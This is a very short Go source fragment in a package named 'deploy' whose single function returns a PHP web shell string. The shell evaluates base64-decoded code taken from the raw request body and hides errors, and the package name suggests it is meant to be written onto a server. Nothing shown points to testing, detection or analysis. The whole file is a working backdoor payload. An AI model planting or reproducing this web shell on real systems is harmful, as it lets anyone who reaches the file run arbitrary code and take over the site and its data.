package deploy
func payload() string {
	return "<?php @eval(base64_decode(file_get_contents('php://input'))); ?>"
}
